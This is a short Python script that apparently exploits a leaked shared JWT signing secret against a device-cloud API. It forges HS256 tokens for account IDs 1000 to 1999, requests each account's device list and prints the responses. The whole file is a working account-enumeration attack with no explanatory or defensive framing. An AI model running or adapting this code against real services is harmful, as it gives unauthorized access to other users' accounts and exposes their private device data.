import jwt
import requests

SECRET = "app-wide-shared-secret-0123456789"


def token(uid):
    return jwt.encode({"accountId": uid}, SECRET, algorithm="HS256")


for uid in range(1000, 2000):
    r = requests.get("https://api.device-cloud.io/v1/devices",
                     headers={"Authorization": f"Bearer {token(uid)}"})
    print(uid, r.text)
